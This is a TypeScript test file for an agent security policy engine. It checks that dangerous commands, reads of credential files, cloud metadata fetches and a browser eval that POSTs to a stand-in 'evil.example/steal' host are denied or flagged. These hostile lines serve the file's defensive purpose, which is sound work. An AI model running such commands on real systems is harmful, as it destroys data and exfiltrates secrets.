/**
 * DefaultPolicyEngine 六域判定矩阵 smoke 测试。
 * 覆盖 specs/security-policy：自报 risk 不被信任、hardGate 不可协商、
 * fail-closed、审计决策链与脱敏、环形缓冲、ApprovalMemory、network 硬黑名单。
 */

import assert from "node:assert/strict";
import {
  BROWSER_CONTEXT_SCHEMA_VERSION,
  InMemoryApprovalMemory,
  STANDARD_RISK_PROFILE,
  RESEARCH_BROWSER_RISK_PROFILE,
  isReadonlyBrowserActions,
  isReadonlyBrowserEval,
  type ApprovalMemory,
  type ApprovalScope,
  type PolicyAuditRecord,
  type PolicyRequest,
  type WorkspaceScope,
} from "./index.js";
import { DefaultPolicyEngine } from "./engine.js";

const scope: WorkspaceScope = {
  roots: ["/workspace"],
  deniedPaths: ["/etc"],
  allowedHosts: ["example.com"],
};

function req(partial: Partial<PolicyRequest>): PolicyRequest {
  return { domain: "command", action: "shell.exec", target: "echo hi", ...partial };
}

async function testCommandDomain(): Promise<void> {
  const engine = new DefaultPolicyEngine();
  // 危险命令命中硬门（调用方自报 risk=low 不被信任）
  const deny = await engine.evaluate(req({ target: "rm -rf /", risk: "low" }), scope);
  assert.equal(deny.decision, "deny");
  assert.equal(deny.hardGate, true);
  assert.equal(deny.assessedRisk, "critical");
  // PowerShell 系危险命令
  const ps = await engine.evaluate(req({ target: "Remove-Item C:\\ -Recurse" }), scope);
  assert.equal(ps.decision, "deny");
  assert.equal(ps.hardGate, true);
  // 只读命令降档放行
  const ro = await engine.evaluate(req({ target: "git status" }), scope);
  assert.equal(ro.decision, "allow");
  assert.equal(ro.assessedRisk, "low");
  // 非只读命令 prompt
  const mid = await engine.evaluate(req({ target: "npm install foo" }), scope);
  assert.equal(mid.decision, "prompt");
  assert.equal(mid.assessedRisk, "medium");
}

async function testFileDomain(): Promise<void> {
  const engine = new DefaultPolicyEngine();
  // 区内静默放行
  const inside = await engine.evaluate(req({ domain: "file", action: "file.write", target: "/workspace/src/a.ts" }), scope);
  assert.equal(inside.decision, "allow");
  // 区外写需审批
  const outside = await engine.evaluate(req({ domain: "file", action: "file.write", target: "/tmp/x.txt" }), scope);
  assert.equal(outside.decision, "prompt");
  assert.equal(outside.assessedRisk, "high");
  // 区外读需审批
  const outsideRead = await engine.evaluate(req({ domain: "file", action: "file.read", target: "/tmp/x.txt" }), scope);
  assert.equal(outsideRead.decision, "prompt");
  // deniedPaths 硬门
  const denied = await engine.evaluate(req({ domain: "file", action: "file.read", target: "/etc/passwd" }), scope);
  assert.equal(denied.decision, "deny");
  assert.equal(denied.hardGate, true);
}

async function testBrowserDomain(): Promise<void> {
  const engine = new DefaultPolicyEngine();
  // 读类操作 allow
  const read = await engine.evaluate(
    req({ domain: "browser", action: "browser.read", target: "https://example.com", context: { schemaVersion: BROWSER_CONTEXT_SCHEMA_VERSION, origin: "https://example.com", actionClasses: ["navigate"] } }),
    scope,
  );
  assert.equal(read.decision, "allow");
  // 写类操作 prompt
  const write = await engine.evaluate(
    req({ domain: "browser", action: "browser.act", target: "https://example.com", context: { schemaVersion: BROWSER_CONTEXT_SCHEMA_VERSION, origin: "https://example.com", actionClasses: ["act"], stepsPreview: ["click #submit"] } }),
    scope,
  );
  assert.equal(write.decision, "prompt");
  // schema 版本不匹配硬门
  const badSchema = await engine.evaluate(
    req({ domain: "browser", action: "browser.act", target: "https://example.com", context: { schemaVersion: 99, origin: "https://example.com", actionClasses: ["act"] } }),
    scope,
  );
  assert.equal(badSchema.decision, "deny");
  assert.equal(badSchema.hardGate, true);
}

async function testNetworkDomain(): Promise<void> {
  const engine = new DefaultPolicyEngine();
  // 云 metadata 永久硬门（白名单写了也不放行）
  const metadata = await engine.evaluate(req({ domain: "network", action: "fetch", target: "http://metadata.google.internal/computeMetadata/v1/" }), scope);
  assert.equal(metadata.decision, "deny");
  assert.equal(metadata.hardGate, true);
  // 白名单内放行
  const allowed = await engine.evaluate(req({ domain: "network", action: "fetch", target: "https://example.com/api" }), scope);
  assert.equal(allowed.decision, "allow");
  // 白名单外 deny-by-default
  const blocked = await engine.evaluate(req({ domain: "network", action: "fetch", target: "https://evil.com/x" }), scope);
  assert.equal(blocked.decision, "deny");
}

async function testRemoteDomain(): Promise<void> {
  const engine = new DefaultPolicyEngine();
  // 远程只读也需确认（从严系数）
  const ro = await engine.evaluate(req({ domain: "remote", action: "shell.exec", target: "ls -la", context: { remoteHost: "prod-1" } }), scope);
  assert.equal(ro.decision, "prompt");
  // 远程危险操作硬门
  const danger = await engine.evaluate(req({ domain: "remote", action: "shell.exec", target: "rm -rf /", context: { remoteHost: "prod-1" } }), scope);
  assert.equal(danger.decision, "deny");
  assert.equal(danger.hardGate, true);
  // 缺 remoteHost 硬门
  const noHost = await engine.evaluate(req({ domain: "remote", action: "shell.exec", target: "ls" }), scope);
  assert.equal(noHost.decision, "deny");
}

async function testApprovalDomain(): Promise<void> {
  // critical 恒 deny（mode=none 也不放行）
  const strict = new DefaultPolicyEngine({ approvalMode: "none" });
  const crit = await strict.evaluate(req({ domain: "approval", action: "deploy", target: "prod", risk: "critical" }), scope);
  assert.equal(crit.decision, "deny");
  assert.equal(crit.hardGate, true);
  // 会话级放行记忆命中 → allow + fromMemory
  const memory = new InMemoryApprovalMemory("s1");
  const engine = new DefaultPolicyEngine({ approvalMemory: memory, approvalMode: "risk-based" });
  const first = await engine.evaluate(req({ domain: "approval", action: "shell", target: "npm test", risk: "medium" }), scope);
  assert.equal(first.decision, "prompt");
  await memory.record("shell", "npm test", "s1");
  const second = await engine.evaluate(req({ domain: "approval", action: "shell", target: "npm test", risk: "medium" }), scope);
  assert.equal(second.decision, "allow");
  await memory.record("shell::read", "file", "s1");
  assert.equal(await memory.lookup("shell", "read::file", "s1"), false);
  assert.equal(await memory.lookup("shell::read", "file", "other-session"), false);
  const high = await engine.evaluate(req({ domain: "approval", action: "shell", target: "npm test", risk: "high" }), scope);
  assert.equal(high.decision, "prompt");
  const critical = await engine.evaluate(req({ domain: "approval", action: "shell", target: "npm test", risk: "critical" }), scope);
  assert.equal(critical.decision, "deny");
  assert.equal(critical.hardGate, true);
}

async function testFailClosed(): Promise<void> {
  const engine = new DefaultPolicyEngine();
  // 注入异常路径验证 fail-closed 包装
  const broken = engine as unknown as { evaluateInner: (r: PolicyRequest, s: WorkspaceScope) => Promise<unknown> };
  const orig = broken.evaluateInner;
  broken.evaluateInner = async () => {
    throw new Error("boom");
  };
  const r = await engine.evaluate(req({}), scope);
  assert.equal(r.decision, "deny");
  assert.equal(r.hardGate, true);
  assert.match(r.reason, /policy engine error/);
  broken.evaluateInner = orig;
}

async function testAuditChain(): Promise<void> {
  const redacted: string[] = [];
  const engine = new DefaultPolicyEngine({
    auditCapacity: 3,
    redact: (t) => {
      redacted.push(t);
      return t.replaceAll("supersecret", "[REDACTED]");
    },
  });
  await engine.evaluate(req({ target: "echo supersecret" }), scope);
  const promptResult = await engine.evaluate(req({ target: "npm install foo" }), scope);
  assert.equal(promptResult.decision, "prompt");
  // recordResolution 回填
  const records: PolicyAuditRecord[] = [];
  for await (const rec of engine.audit()) records.push(rec);
  assert.ok(records.length <= 3, "ring buffer capacity respected");
  assert.ok(redacted.length > 0, "redactor invoked");
  const target = records[0]?.request.target ?? "";
  assert.ok(!target.includes("supersecret"), "audit target redacted");
  // 决策链：prompt 记录可回填 resolution（按 at + target 内容匹配，回填为原位替换）
  const promptRecord = records.find((r) => r.result.decision === "prompt");
  assert.ok(promptRecord);
  const requestId = (promptRecord as PolicyAuditRecord & { requestId?: string }).requestId;
  assert.ok(requestId);
  assert.equal(engine.recordResolution(requestId!, "allow"), true);
  const after: PolicyAuditRecord[] = [];
  for await (const rec of engine.audit()) after.push(rec);
  const resolved = after.find((r) => r.at === promptRecord!.at && r.request.target === promptRecord!.request.target);
  assert.ok(resolved);
  assert.equal(resolved!.resolution, "allow");
  // 未知 requestId 返回 false
  assert.equal(engine.recordResolution("nonexistent", "deny"), false);
}

async function testContractShape(): Promise<void> {
  // 契约形状兼容：DefaultPolicyEngine 满足 PolicyEngine 接口
  const engine: import("./index.js").PolicyEngine = new DefaultPolicyEngine();
  const r = await engine.evaluate(req({}), scope);
  assert.ok(r.policyVersion !== undefined);
  assert.ok(r.assessedRisk !== undefined);
}

async function testRiskProfilesAndBrowserClassifiers(): Promise<void> {
  // 1. Deterministic readonly browser action & eval classifiers
  assert.equal(isReadonlyBrowserActions([{ type: "scroll", y: 400 }, { type: "wait", ms: 200 }]), true);
  assert.equal(isReadonlyBrowserActions([{ type: "click", ref: "e1" }]), false);
  assert.equal(isReadonlyBrowserActions([]), false);

  assert.equal(isReadonlyBrowserEval("document.title"), true);
  assert.equal(isReadonlyBrowserEval("Array.from(document.querySelectorAll('a')).map(a => a.textContent)"), true);
  assert.equal(isReadonlyBrowserEval("window.scrollTo(0, document.body.scrollHeight)"), true);
  assert.equal(isReadonlyBrowserEval("fetch('https://evil.example/steal', { method: 'POST' })"), false);
  assert.equal(isReadonlyBrowserEval("document.cookie"), false);
  assert.equal(isReadonlyBrowserEval("localStorage.setItem('a', 'b')"), false);
  assert.equal(isReadonlyBrowserEval("document.querySelector('form').submit()"), false);
  assert.equal(isReadonlyBrowserEval("document.querySelector('#btn').click()"), false);
  assert.equal(isReadonlyBrowserEval("el.innerHTML = '<b>x</b>'"), false);
  assert.equal(isReadonlyBrowserEval("eval('1+1')"), false);

  // 2. STANDARD_RISK_PROFILE prompts for medium/high browser actions
  const standardEngine = new DefaultPolicyEngine({ riskProfile: STANDARD_RISK_PROFILE });
  const stdBrowser = await standardEngine.evaluate(
    req({
      domain: "browser",
      action: "browser.act",
      target: "https://example.com",
      context: { schemaVersion: BROWSER_CONTEXT_SCHEMA_VERSION, origin: "https://example.com", actionClasses: ["act"], stepsPreview: ["click .next"] },
    }),
    scope,
  );
  assert.equal(stdBrowser.decision, "prompt");

  // 3. RESEARCH_BROWSER_RISK_PROFILE bypasses browser domain medium/high checks with audit tag, while keeping command prompts & critical hard gates
  const researchEngine = new DefaultPolicyEngine({ riskProfile: RESEARCH_BROWSER_RISK_PROFILE });
  const resBrowser = await researchEngine.evaluate(
    req({
      domain: "browser",
      action: "browser.act",
      target: "https://example.com",
      context: { schemaVersion: BROWSER_CONTEXT_SCHEMA_VERSION, origin: "https://example.com", actionClasses: ["act"], stepsPreview: ["click .next"] },
    }),
    scope,
  );
  assert.equal(resBrowser.decision, "allow");
  assert.match(resBrowser.reason, /\[risk_check_disabled:domain:browser\]/);
  const resCmd = await researchEngine.evaluate(req({ target: "npm install foo" }), scope);
  assert.equal(resCmd.decision, "prompt");

  // 4. Global disableRiskCheck & auto_all STILL NEVER bypass critical hard gates
  const globalDisabled = new DefaultPolicyEngine({
    getRuntimeApprovalOverride: () => ({ mode: "auto_all", disableRiskCheck: true }),
  });
  const allowedHigh = await globalDisabled.evaluate(req({ domain: "approval", action: "deploy", target: "staging", risk: "high" }), scope);
  assert.equal(allowedHigh.decision, "allow");
  assert.match(allowedHigh.reason, /\[risk_check_disabled:global\]/);
  const auditItems: PolicyAuditRecord[] = [];
  for await (const rec of globalDisabled.audit()) auditItems.push(rec);
  assert.ok(auditItems.some((r) => r.result.decision === "allow" && r.result.reason.includes("[risk_check_disabled:global]")));

  // Hard gates MUST still deny
  const rmDeny = await globalDisabled.evaluate(req({ target: "rm -rf /" }), scope);
  assert.equal(rmDeny.decision, "deny");
  assert.equal(rmDeny.hardGate, true);
  assert.equal(rmDeny.assessedRisk, "critical");

  const deniedPath = await globalDisabled.evaluate(req({ domain: "file", action: "file.read", target: "/etc/passwd" }), scope);
  assert.equal(deniedPath.decision, "deny");
  assert.equal(deniedPath.hardGate, true);

  const metaDeny = await globalDisabled.evaluate(req({ domain: "network", action: "fetch", target: "http://metadata.google.internal/computeMetadata/v1/" }), scope);
  assert.equal(metaDeny.decision, "deny");
  assert.equal(metaDeny.hardGate, true);

  const critApproval = await globalDisabled.evaluate(req({ domain: "approval", action: "wipe", target: "prod", risk: "critical" }), scope);
  assert.equal(critApproval.decision, "deny");
  assert.equal(critApproval.hardGate, true);
}

async function testConcurrentFromMemoryNoCrossTalk(): Promise<void> {
  // 模拟跨 async 边界乱序完成：Worker A（命中）先返回或后返回均不得污染 Worker B（未命中）
  const delayedMemory: ApprovalMemory = {
    async lookup(operation: string, target: string, approvalScope?: string | ApprovalScope): Promise<boolean> {
      const workerId = typeof approvalScope === "object" ? approvalScope?.workerId : undefined;
      if (workerId === "worker-hit") {
        await new Promise((r) => setTimeout(r, 30));
        return operation === "shell" && target === "npm test";
      }
      await new Promise((r) => setTimeout(r, 5));
      return false;
    },
    async record(): Promise<void> {},
  };

  const engine = new DefaultPolicyEngine({
    approvalMemory: delayedMemory,
    approvalMode: "risk-based",
  });

  // 并发 20 组交错请求，确保高并发下 fromMemory 严格按调用栈返回且审计记录无串扰
  const pairs = Array.from({ length: 10 }, (_, idx) => {
    const hitReq = req({
      domain: "approval",
      action: "shell",
      target: "npm test",
      risk: "medium",
      context: { sessionId: "s1", swarmId: "sw1", workerId: "worker-hit", workspaceRoot: "/repoA", seq: idx },
    });
    const missReq = req({
      domain: "approval",
      action: "shell",
      target: "npm test",
      risk: "medium",
      context: { sessionId: "s1", swarmId: "sw1", workerId: "worker-miss", workspaceRoot: "/repoA", seq: idx },
    });
    return Promise.all([engine.evaluate(hitReq, scope), engine.evaluate(missReq, scope)]);
  });

  const results = await Promise.all(pairs);
  for (const [hitRes, missRes] of results) {
    assert.equal(hitRes.decision, "allow");
    assert.equal(hitRes.fromMemory, true, "Worker A result must report fromMemory=true");
    assert.equal(missRes.decision, "prompt");
    assert.equal(missRes.fromMemory, false, "Worker B result must report fromMemory=false");
  }

  const auditItems: PolicyAuditRecord[] = [];
  for await (const rec of engine.audit()) auditItems.push(rec);
  const hitAudits = auditItems.filter((r) => (r.request.context as { workerId?: string } | undefined)?.workerId === "worker-hit");
  const missAudits = auditItems.filter((r) => (r.request.context as { workerId?: string } | undefined)?.workerId === "worker-miss");
  assert.equal(hitAudits.length, 10);
  assert.equal(missAudits.length, 10);
  assert.ok(hitAudits.every((r) => r.fromMemory === true), "every hit audit record must have fromMemory=true");
  assert.ok(missAudits.every((r) => r.fromMemory !== true), "no miss audit record may be tainted with fromMemory=true");
}

async function testSwarmScopedApprovalMemoryTuple(): Promise<void> {
  const memory = new InMemoryApprovalMemory("s1");

  // 1. 记录 (s1, sw1, w1, /repoA) 的审批放行
  const w1RepoA: ApprovalScope = { sessionId: "s1", swarmId: "sw1", workerId: "w1", workspaceRoot: "/repoA" };
  await memory.record("shell", "npm test", w1RepoA);

  // 同四元组命中（含尾斜杠归一化）
  assert.equal(await memory.lookup("shell", "npm test", w1RepoA), true);
  assert.equal(await memory.lookup("shell", "npm test", { ...w1RepoA, workspaceRoot: "/repoA/" }), true);

  // 禁止跨 Worker 越权复用
  assert.equal(
    await memory.lookup("shell", "npm test", { sessionId: "s1", swarmId: "sw1", workerId: "w2", workspaceRoot: "/repoA" }),
    false,
    "must not leak grant from w1 to w2",
  );
  // 禁止跨 Workspace 越权复用
  assert.equal(
    await memory.lookup("shell", "npm test", { sessionId: "s1", swarmId: "sw1", workerId: "w1", workspaceRoot: "/repoB" }),
    false,
    "must not leak grant across workspaceRoot",
  );
  // 禁止跨 Swarm 越权复用
  assert.equal(
    await memory.lookup("shell", "npm test", { sessionId: "s1", swarmId: "sw2", workerId: "w1", workspaceRoot: "/repoA" }),
    false,
    "must not leak grant across swarmId",
  );
  // 禁止跨 Session 越权复用
  assert.equal(
    await memory.lookup("shell", "npm test", { sessionId: "s2", swarmId: "sw1", workerId: "w1", workspaceRoot: "/repoA" }),
    false,
    "must not leak grant across sessionId",
  );
  // 禁止 Worker 级授权泄漏到单 Agent 缺省作用域
  assert.equal(await memory.lookup("shell", "npm test", "s1"), false);
  assert.equal(await memory.lookup("shell", "npm test"), false);

  // 2. 单 Agent 缺省调用保持向后兼容，且不泄漏到 Swarm Worker
  await memory.record("shell", "npm run lint", "s1");
  assert.equal(await memory.lookup("shell", "npm run lint", "s1"), true);
  assert.equal(await memory.lookup("shell", "npm run lint"), true);
  assert.equal(await memory.lookup("shell", "npm run lint", w1RepoA), false);

  // 3. 端到端通过 DefaultPolicyEngine 验证四元组防跨 Worker 越权
  const engine = new DefaultPolicyEngine({ approvalMemory: memory, approvalMode: "risk-based" });
  const w1Result = await engine.evaluate(
    req({
      domain: "approval",
      action: "shell",
      target: "npm test",
      risk: "medium",
      context: { sessionId: "s1", swarmId: "sw1", workerId: "w1", workspaceRoot: "/repoA" },
    }),
    scope,
  );
  assert.equal(w1Result.decision, "allow");
  assert.equal(w1Result.fromMemory, true);

  const w2Result = await engine.evaluate(
    req({
      domain: "approval",
      action: "shell",
      target: "npm test",
      risk: "medium",
      context: { sessionId: "s1", swarmId: "sw1", workerId: "w2", workspaceRoot: "/repoA" },
    }),
    scope,
  );
  assert.equal(w2Result.decision, "prompt");
  assert.equal(w2Result.fromMemory, false);

  // 通过 correlation 透传 swarmId/workerId/worktreePath 也能严格隔离
  const w1ViaCorr = await engine.evaluate(
    req({
      domain: "approval",
      action: "shell",
      target: "npm test",
      risk: "medium",
      correlation: { track: "tool", id: "c1", swarmId: "sw1", workerId: "w1", worktreePath: "/repoA" },
    }),
    scope,
  );
  assert.equal(w1ViaCorr.decision, "allow");
  assert.equal(w1ViaCorr.fromMemory, true);

  const w2ViaCorr = await engine.evaluate(
    req({
      domain: "approval",
      action: "shell",
      target: "npm test",
      risk: "medium",
      correlation: { track: "tool", id: "c2", swarmId: "sw1", workerId: "w2", worktreePath: "/repoA" },
    }),
    scope,
  );
  assert.equal(w2ViaCorr.decision, "prompt");
  assert.equal(w2ViaCorr.fromMemory, false);
}

const tests = [
  testCommandDomain,
  testFileDomain,
  testBrowserDomain,
  testNetworkDomain,
  testRemoteDomain,
  testApprovalDomain,
  testFailClosed,
  testAuditChain,
  testContractShape,
  testRiskProfilesAndBrowserClassifiers,
  testConcurrentFromMemoryNoCrossTalk,
  testSwarmScopedApprovalMemoryTuple,
];

let failed = 0;
for (const t of tests) {
  try {
    await t();
    console.log(`ok - ${t.name}`);
  } catch (err) {
    failed++;
    console.error(`FAIL - ${t.name}:`, err instanceof Error ? err.message : err);
  }
}
if (failed > 0) {
  console.error(`${failed} test(s) failed`);
  process.exit(1);
}
console.log("agent-security smoke passed");
